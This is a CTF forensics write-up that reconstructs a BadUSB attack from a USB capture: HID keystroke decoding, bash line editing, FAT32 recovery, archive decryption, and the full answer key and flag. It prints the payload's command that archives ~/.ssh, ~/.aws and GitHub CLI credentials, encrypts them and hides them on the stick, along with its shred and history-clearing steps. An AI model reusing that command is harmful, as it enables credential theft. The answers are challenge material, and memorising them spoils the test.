# Mahlzeit - idktheCTF 2026

| Player | Team | Category |
|---|---|---|
| zham | 0xZen | Misc/Forensics |

**Flag:** `idk{th3_c4ptur3_r3m3mb3rs_wh4t_shr3d_f0rg0t_a8089bc9}`

---

## 1. What we got

> A visitor sat at our release engineer's unlocked workstation for about two minutes at lunch. They left with the USB stick they plugged in. We happened to be capturing USB traffic for a keyboard driver bug, so we have the whole visit. Answer the incident team's questions to get the flag.

Misc/Forensics, 400 points, 84 solves, author ___jason___. The handout `mahlzeit.zip` has three files:

| File | Size | What it is |
|---|---|---|
| `capture.pcapng` | 8,467,288 | USB bus 1 from Linux usbmon, all times UTC |
| `ir_questions.py` | 9,770 | the ten questions; checks each answer with scrypt and decrypts the flag when all ten are right |
| `README.txt` | 1,096 | hints: the capture was started over SSH at 12:30 UTC and `lsusb -v` was run once; hashes are SHA-256; Q9 is the passphrase exactly as openssl got it |

The questions are:

1. What VID:PID does the rogue device claim? (like 1234:abcd)
2. What is the volume label of its drive?
3. What UTC offset is the workstation's clock set to? (like +05:30)
4. What is the SHA-256 of the public key file the payload used?
5. Which file, as a path from the root of the drive, holds the stolen archive?
6. What is the SHA-256 of that file as it was left on the drive?
7. What PBKDF2 iteration count did the payload use?
8. What key was in the shredded file?
9. What exact passphrase did openssl use? (case-sensitive)
10. Which AWS access key ID can assume the release-publishing role?

`ir_questions.py` is also a local oracle: `verdict(i, answer)` normalizes one answer and compares its scrypt digest, so every candidate can be checked offline. Only when all ten are right does `open_flag()` derive a key from the ten normalized answers and decrypt the flag box.

![the Mahlzeit challenge dialog](assets/01-challenge.png)

---

## 2. The USB capture and the rogue device

`capture.pcapng` is pcapng with one interface of linktype 220 (`USB_LINUX_MMAPPED`), 8,396 packets from 12:30:04.529 to 12:46:52.913 UTC. Each packet is a 64-byte `mon_bin_hdr` (id, type S/C, xfer type, endpoint, device, bus, flags, timestamp, status, length, len_cap, 8-byte setup, ...) followed by the data; the setup packet lives inside the header.

There are four devices on the bus:

| Device | What it is | Traffic |
|---|---|---|
| dev 1 | xHCI root hub | hub control requests |
| dev 2 | Logitech USB Keyboard | 90 interrupt IN reports |
| dev 3 | USB Optical Mouse | 2,371 reports |
| dev 7 | appears 12:40:56.685, gone 12:42:55.977 | control, interrupt IN 0x83, bulk OUT 0x02, bulk IN 0x81 |

Device 7 is the stick the visitor plugged in. Its device descriptor is `12 01 00 02 00 00 00 40 81 07 67 55 26 01 01 02 03 01`: VID `0x0781`, PID `0x5567`, strings "SanDisk", "Cruzer Blade", and a serial number. Its configuration has two interfaces: interface 0 is mass storage (class 08/06/50, bulk-only, 512-byte endpoints 0x02 and 0x81) and interface 1 is a HID boot keyboard (class 03/01/01, interrupt IN 0x83, 8 bytes, a standard boot-keyboard report descriptor). It is a BadUSB stick: a real SanDisk controller plus a hidden keyboard that types the payload.

So Q1 is `0781:5567`.

---

## 3. A German keyboard, and a lunch break

The HID reports are 8-byte boot-keyboard reports (modifier byte, reserved, six keycodes). The first thing the rogue keyboard does at 12:41:01.330 is press LCtrl+LAlt+T (`05` then key `0x17`), which opens a terminal on this desktop. The text that follows only makes sense with a German QWERTZ layout: Y and Z are swapped, Shift+2 is `"`, Shift+4 `$`, Shift+7 `/`, Shift+8 `(`, Shift+9 `)`, Shift+0 `=`, AltGr+`<` is `|`, AltGr+`+` is `~`, AltGr+Q is `@`, and 0x36 is `,` while 0x37 is `.`.

Two more details are easy to miss:

- The `^` key (usage 0x35) and the `´` key (0x2e) are dead keys. `^` followed by Space produces a single `^`, and `´` followed by `e` produces `é`.
- With NumLock on, the keypad decimal key (0x63) produces a comma on a German keypad, not a dot.

CapsLock and NumLock come from the keyboard LED output reports (`SET_REPORT`, bmRequestType 0x21, wValue 0x0200, one byte: bit0 NumLock, bit1 CapsLock). At plug-in the LEDs are 0x03, so CapsLock was left on by the engineer, who had typed `MAHLZEIT` on the real keyboard at 12:30:27 (`bin kurz essen, bis gleich` before that, with a couple of backspaces). The payload turns CapsLock off, types `$`, turns it on for `USER`, off, on for `CONF-SWAG`, and off again before Enter.

The rogue device types five command lines. The first is `cd /media/$USER/CONF-SWAG` (with CapsLock toggles for the capitals). The second is `openssl rand -hex 32 > k`. The third is a decoy that is cancelled with Ctrl+C: a full `tar czf - -C ~ .ssh .aws .config/gh | openssl enc -aes-256-cbc -pbkdf2 -iter 600000 -salt -pass "pass:$(cat k)"...` line, no Enter. The fourth is the real one, typed in a hurry with random noise after the passphrase and repaired with Backspace, Ctrl+W and Ctrl+Y. The last three are `openssl pkeyutl -encrypt -pubin -inkey .sys/pub.pem -in k -out .sys/k.bin` (recalled from history with Up Up, Home, Right x8, DEL x16), `shred -n1 -z -u k`, and `cd; history -c; exit`.

---

## 4. Held keys: the line that openssl actually got

The HID reports only show a key going down and later coming up. When a key is held, the host repeats it: with the GNOME defaults of 500 ms delay and 30 ms period, three keys in this capture auto-repeat although each appears as one press:

| Key | Held | Repeats | Effect |
|---|---|---|---|
| `0` (0x27) | 545 ms (12:41:49.558 to 50.103) | 2 | `-iter 4820` becomes `-iter 482000` |
| Backspace (0x2a) | 605 ms (12:42:03.872 to 04.477) | 4 | deletes `_x9TS` in the noise string |
| Left (0x50) | 1,715 ms (12:42:07.080 to 08.795) | 41 | 42 cursor moves to the left |

The first repeat is the answer to Q7: `482000` (the checker confirms it). The third one moves the cursor much further than the payload intended, and that changes the passphrase.

The payload types the noise `'~^0S*Ec4,<TAB>ä<ST9x_`, then Backspace (held) deletes `_x9TS`, it types `c-§`, moves Left twice, Backspace deletes the `c`, presses End, and types `´e$'` (which the terminal composes to `é$'`). Then it presses Ctrl+W four times. On this shell Ctrl+W is bash's `unix-word-rubout`, which kills back to whitespace, and consecutive kills are prepended into one kill ring entry:

1. `ä<-§é$'` (up to the tab)
2. `k)"'~^0S*Ec4,<TAB>` (up to the space after `cat`)
3. `"pass:$(cat ` (up to the space after `-pass`)
4. `-pass ` (up to the space after the path quote)

The kill ring is now `-pass "pass:$(cat k)"'~^0S*Ec4,<TAB>ä<-§é$'`. A Backspace removes the trailing space, the held Left key moves the cursor to column 90, right before `-out`, and Ctrl+Y yanks the ring there. The physical Y key on a QWERTZ keyboard is HID usage 0x1d, so Ctrl on it is Ctrl+Y (yank), not Ctrl+Z. Space, End, Enter, and the shell runs:

```
tar czf - -C ~ .ssh .aws .config/gh | openssl enc -aes-256-cbc -pbkdf2 -iter 482000 -salt -pass "pass:$(cat k)"'~^0S*Ec4,<TAB>ä<-§é$' -out '.Trash-1000/files/Agenda (copy).pdf'
```

Adjacent quoted words concatenate, so the `-pass` argument is `pass:$(cat k)` followed by the single-quoted noise. Command substitution strips the trailing newline of `k`, and the tab inside the single quotes survives. The passphrase openssl got is therefore the 64-hex key from `k` followed by `~^0S*Ec4,` + tab + `ä<-§é$` (80 characters):

```
daae0c607a7c10bbd468fd2ae60ee17d3d82e392d27f2367f18c1f3c14b86c2a~^0S*Ec4,<TAB>ä<-§é$
```

The path from the noise to the passphrase is the part that took the longest. My first guess was that the passphrase is just the key: Q9 rejected it and the archive did not decrypt. A zsh model of Ctrl+W (which kills back to the start of the word using `$WORDCHARS`) gave only the key, the key plus a space, `$ (cat k)` or an empty substitution, none of which matched. Only the bash `unix-word-rubout` model with the held Left key and the yank reproduced the exact passphrase, and the checker accepted it.

![HID reports to passphrase: German dead keys, held keys, bash Ctrl+W and Ctrl+Y](assets/03-keystrokes.png)

---

## 5. The drive: FAT32, timestamps and the shredded key

The mass-storage interface is SCSI bulk-only: a 31-byte CBW (`USBC`), a data phase, and a 13-byte CSW (`USBS`). READ(10) and WRITE(10) carry an LBA and a sector count; replaying the writes in order rebuilds the drive. The partition starts at LBA 2048: FAT32, 16 sectors per cluster, 32 reserved sectors, two FATs of 14,649 sectors, root cluster 2, data at LBA 31378.

- Q2: the boot sector's label field is `CONF-SWAG` (the directory entry's short name looks odd because the label is 9 characters).
- Q3: FAT stores local time. The archive's FAT create time is 13:42:09 while its first write is at 12:42:09 UTC, so the workstation clock is at `+01:00`. The same hour appears on `k` (13:41:11 vs 12:41:11 UTC) and `k.bin` (13:42:25 vs 12:42:25 UTC).
- Q4: `.sys/pub.pem` is 451 bytes in cluster 16, SHA-256 `a0af6c4adaa3fd2f07dc3dcb38f1d024f6681542b15c12d31897efb3dbe1bae9`.
- Q5 and Q6: `.Trash-1000/files/Agenda (copy).pdf` is 54,160 bytes in clusters 12, 13, 14, 20, 21, 23, 24. It starts with `Salted__` and a salt, so it is not a PDF but openssl enc output. SHA-256 `901978c5a444e8de36e2e18b2c51b6a3bf49338f91ec80d0e4dc72cdec3b0e76`.
- Q8: `k` was created by `openssl rand -hex 32 > k` and lived in cluster 11. `shred -n1 -z -u k` overwrote the cluster with random bytes and then zeros and unlinked the entry, but the original write at 12:41:11.730 is still in the capture: 64 hex characters and a newline. The key is `daae0c607a7c10bbd468fd2ae60ee17d3d82e392d27f2367f18c1f3c14b86c2a`.

![timeline of the drive writes and the clock offset](assets/04-timeline.png)

---

## 6. Decrypting the archive

With the passphrase from Q9, the archive decrypts at 482000 PBKDF2-HMAC-SHA256 iterations with AES-256-CBC (salt `ef7e16d9ac317ca1`) to a gzip stream, and the tar inside holds what the payload took from the home directory:

| File | Notes |
|---|---|
| `.ssh/id_ed25519`, `.ssh/id_ed25519.pub`, `.ssh/config`, `.ssh/known_hosts` | 97,200-byte known_hosts |
| `.aws/config` | `[profile publish]` with `role_arn = arn:aws:iam::735007539793:role/ReleasePublisher` and `source_profile = build` |
| `.aws/credentials` | `[default]`, `[build]`, `[sandbox]` access keys |
| `.config/gh/hosts.yml`, `.config/gh/config.yml` | GitHub CLI token for `mkessler` |

The `publish` profile has no credentials of its own: it assumes `ReleasePublisher` through `source_profile = build`. The `[build]` access key ID is `AKIAP5AW4CPHDZFEACTG`, which answers Q10. The `[default]` and `[sandbox]` keys are there as decoys.

### The same decryption in CyberChef

The capture work (usbmon pcapng, HID reports, the line editing, the SCSI replay and the FAT32 image) is not something CyberChef can do: it has no usbmon parser, no HID decoder and no filesystem reader, so those stages need the solver script (or Wireshark plus manual work). The openssl layer, however, can be reproduced in the browser with stock CyberChef operations, using the passphrase from Q9 and the archive bytes after the 16-byte `Salted__` + salt header:

1. `Derive PBKDF2 key`: passphrase = the Q9 passphrase (UTF8), key size 384 bits, iterations 482000, hashing function SHA256, salt `ef7e16d9ac317ca1` (Hex). The 96 hex digits of output are the 32-byte AES-256 key followed by the 16-byte IV: `4528cd2492757dcc545eaf784cd2e0077a1542a7fc146b760080b7a4d3fe28d5` and `e34f29cdc8541a8664665e32c394b02d`.
2. `AES Decrypt`: key and IV as above (Hex), mode CBC, input Hex (the ciphertext), output Raw, followed by `Gunzip` and `Untar` (11 files: `.ssh`, `.aws/credentials`, `.aws/config`, `.config/gh`). Adding `Strings` and a `Find / Replace` on `[\s\S]*?(?=\[default\])` shows the credentials block directly.

![CyberChef: Derive PBKDF2 key with the Q9 passphrase, salt and 482000 iterations](assets/05-cyberchef-pbkdf2.png)

![CyberChef: AES Decrypt, Gunzip and Untar listing the 11 files from the archive](assets/07-cyberchef-untar.png)

![CyberChef: AES Decrypt, Gunzip, Strings and Find/Replace showing the .aws/credentials block with AKIAP5AW4CPHDZFEACTG](assets/06-cyberchef-credentials.png)

---

## 7. Flag

All ten answers in order:

| Q | Answer |
|---|---|
| 1 | `0781:5567` |
| 2 | `CONF-SWAG` |
| 3 | `+01:00` |
| 4 | `a0af6c4adaa3fd2f07dc3dcb38f1d024f6681542b15c12d31897efb3dbe1bae9` |
| 5 | `.Trash-1000/files/Agenda (copy).pdf` |
| 6 | `901978c5a444e8de36e2e18b2c51b6a3bf49338f91ec80d0e4dc72cdec3b0e76` |
| 7 | `482000` |
| 8 | `daae0c607a7c10bbd468fd2ae60ee17d3d82e392d27f2367f18c1f3c14b86c2a` |
| 9 | `daae0c607a7c10bbd468fd2ae60ee17d3d82e392d27f2367f18c1f3c14b86c2a~^0S*Ec4,<TAB>ä<-§é$` (real tab) |
| 10 | `AKIAP5AW4CPHDZFEACTG` |

`python3 ir_questions.py --answers answers.txt` prints `All 10 right` and the flag:

```
idk{th3_c4ptur3_r3m3mb3rs_wh4t_shr3d_f0rg0t_a8089bc9}
```

![terminal: solver output, ten answers and the flag](assets/02-solver.png)

Solver: `solve/mahlzeit/solve.py` (attached): parses the pcapng and the usbmon headers, reads the descriptors, decodes the German HID reports with dead keys, CapsLock/NumLock and the 500 ms / 30 ms auto-repeat, emulates bash line editing (Ctrl+W kill ring, Ctrl+Y yank, Backspace, Left/Right/End, Ctrl+V), replays the SCSI writes into a FAT32 image, recovers `k` from the write before the shred, decrypts the archive and extracts the `[build]` key, then checks all ten answers with `ir_questions.py` and prints the flag. The run takes a few seconds. The final archive decryption was also reproduced with stock CyberChef operations (section 6). Working notes are in `notes.md`.

---

## 8. Notes / what I learned

- A usbmon capture is a complete record of what a USB device did: descriptors, HID reports and every mass-storage sector written. `shred` only helps if the overwrite is not captured.
- A held key appears once in the HID stream, but the host repeats it. The 0 key held 545 ms turned 4820 into 482000, and the Left key held 1.7 s moved the cursor 42 columns.
- Layout matters: on German QWERTZ the Y key is where a US keyboard has Z, so Ctrl+Z and Ctrl+Y are swapped, the keypad decimal key is a comma, and `^` and `´` are dead keys that compose with the next character.
- The shell's line editor is part of the evidence. bash's `unix-word-rubout` kills to whitespace and concatenates consecutive kills; zsh's `backward-kill-word` uses `$WORDCHARS` and gives a different result. The passphrase openssl got was the key plus the noise that the yank put inside the `-pass` word.
- Adjacent quoted strings are one shell word. `"pass:$(cat k)"'noise'` passes `pass:<key>noise` to openssl, tab included.
- CyberChef can finish the job once the passphrase is known: `Derive PBKDF2 key` (384 bits, 482000 iterations, SHA256, salt `ef7e16d9ac317ca1`) gives key and IV, then `AES Decrypt` (CBC, Hex) -> `Gunzip` -> `Untar` / `Strings`. It cannot parse the usbmon capture, the HID reports or the FAT image, so the capture analysis stays in code.
- The AWS profile that can assume the role names a `source_profile`; the access key to submit is the source profile's key, not the role's account.
